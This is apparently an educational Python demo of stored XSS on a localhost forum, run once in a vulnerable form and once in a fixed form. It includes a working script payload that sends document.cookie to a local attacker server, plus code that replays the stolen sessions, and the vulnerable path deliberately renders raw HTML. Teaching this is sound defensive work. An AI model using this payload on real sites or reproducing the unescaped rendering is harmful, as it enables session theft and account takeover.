"""Vibe Check #12: "I posted one comment... and stole everyone's login."

A tiny forum on localhost with a comment section, in two versions:
  VULNERABLE  - shows comments as raw HTML, and the session cookie is readable by JavaScript
  FIXED       - escapes comments before showing them (html.escape), session cookie is HttpOnly,
                and a Content-Security-Policy header blocks inline scripts

20 fake users "visit" the page in a real browser engine (jsdom, run by Node) with their own
session cookie. An attacker server on 127.0.0.1 records anything sent to it.
Everything runs on 127.0.0.1 with fake users.
Run:  npm install jsdom@24 && python3 stored_xss.py
"""
import html, json, secrets, subprocess, threading, time, urllib.parse, urllib.request, os
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler

HERE = os.path.dirname(os.path.abspath(__file__))
ATTACKER_PORT = 8829
STOLEN = []


class Forum:
    def __init__(self, fixed):
        self.fixed = fixed
        self.sessions = {secrets.token_hex(16): f"user{i}" for i in range(20)}
        self.comments = [("Ada", "Great post!"), ("Musa", "Thanks, this helped.")]

    def page(self):
        rows = "".join(f"<p><b>{html.escape(a)}</b>: {html.escape(c) if self.fixed else c}</p>" for a, c in self.comments)
        return f"<html><body><h1>Comments</h1>{rows}</body></html>"


def serve_forum(forum, port):
    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path.startswith("/me"):
                ck = dict(c.strip().split("=", 1) for c in self.headers.get("Cookie", "").split(";") if "=" in c)
                who = forum.sessions.get(ck.get("session", ""))
                data = json.dumps({"logged_in_as": who} if who else {"error": "not logged in"}).encode()
                self.send_response(200 if who else 401)
            else:
                data = forum.page().encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                if forum.fixed:
                    self.send_header("Content-Security-Policy", "script-src 'self'")
            self.send_header("Content-Length", str(len(data))); self.end_headers(); self.wfile.write(data)

        def do_POST(self):
            b = json.loads(self.rfile.read(int(self.headers.get("Content-Length", 0))))
            forum.comments.append((b["author"], b["text"]))
            self.send_response(200); self.send_header("Content-Length", "2"); self.end_headers(); self.wfile.write(b"ok")

        def log_message(self, *a):
            pass
    srv = ThreadingHTTPServer(("127.0.0.1", port), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def serve_attacker():
    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            q = dict(urllib.parse.parse_qsl(urllib.parse.urlparse(self.path).query))
            if q.get("c"):
                STOLEN.append(q["c"])
            self.send_response(204); self.end_headers()

        def log_message(self, *a):
            pass
    srv = ThreadingHTTPServer(("127.0.0.1", ATTACKER_PORT), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


VISIT_JS = r"""
const {JSDOM, CookieJar, VirtualConsole} = require('jsdom');
const quiet = new VirtualConsole();   // hide the browser's console noise
const [url, token, httpOnly] = process.argv.slice(2);
const jar = new CookieJar();
jar.setCookieSync(`session=${token}; Path=/${httpOnly === '1' ? '; HttpOnly' : ''}`, url);
JSDOM.fromURL(url, {cookieJar: jar, runScripts: 'dangerously', resources: 'usable', virtualConsole: quiet})
  .then(dom => setTimeout(() => { dom.window.close(); process.exit(0); }, 600))
  .catch(e => { console.error(e.message); process.exit(1); });
"""

PAYLOAD = ("Nice post! <script>var x=new XMLHttpRequest();"
           "x.open('GET','http://127.0.0.1:%d/steal?c='+encodeURIComponent(document.cookie));x.send()</script>" % ATTACKER_PORT)


def visit_all(port, forum, http_only):
    js = os.path.join(HERE, "_visit.js")
    open(js, "w").write(VISIT_JS)
    procs = [subprocess.Popen(["node", js, f"http://127.0.0.1:{port}/", tok, "1" if http_only else "0"], cwd=HERE)
             for tok in forum.sessions]
    for p in procs:
        p.wait()
    time.sleep(0.3)


def run(port, fixed, label):
    STOLEN.clear()
    forum = Forum(fixed); srv = serve_forum(forum, port)
    print(f"\n=== {label} ===")
    req = urllib.request.Request(f"http://127.0.0.1:{port}/", json.dumps({"author": "attacker", "text": PAYLOAD}).encode())
    urllib.request.urlopen(req).read()
    print(f"  attacker posts ONE comment: {PAYLOAD[:40]}...")
    t0 = time.perf_counter(); visit_all(port, forum, http_only=fixed); dt = time.perf_counter() - t0
    tokens = {c.split("session=")[1].split(";")[0] for c in STOLEN if "session=" in c}
    print(f"  20 users read the comments ({dt:.1f} s) -> {len(tokens)} session cookies arrived at the attacker")
    taken = 0
    for tok in tokens:
        r = urllib.request.Request(f"http://127.0.0.1:{port}/me", headers={"Cookie": f"session={tok}"})
        try:
            if json.loads(urllib.request.urlopen(r).read()).get("logged_in_as"):
                taken += 1
        except urllib.error.HTTPError:
            pass
    print(f"  attacker reuses them: logged in as {taken} different users, no passwords needed")
    srv.shutdown()
    return len(tokens), taken


if __name__ == "__main__":
    att = serve_attacker()
    run(8821, False, "VULNERABLE: raw HTML comments, JS-readable cookie")
    run(8822, True, "FIXED: escaped comments + HttpOnly cookie + CSP")
    att.shutdown()
    os.remove(os.path.join(HERE, "_visit.js"))
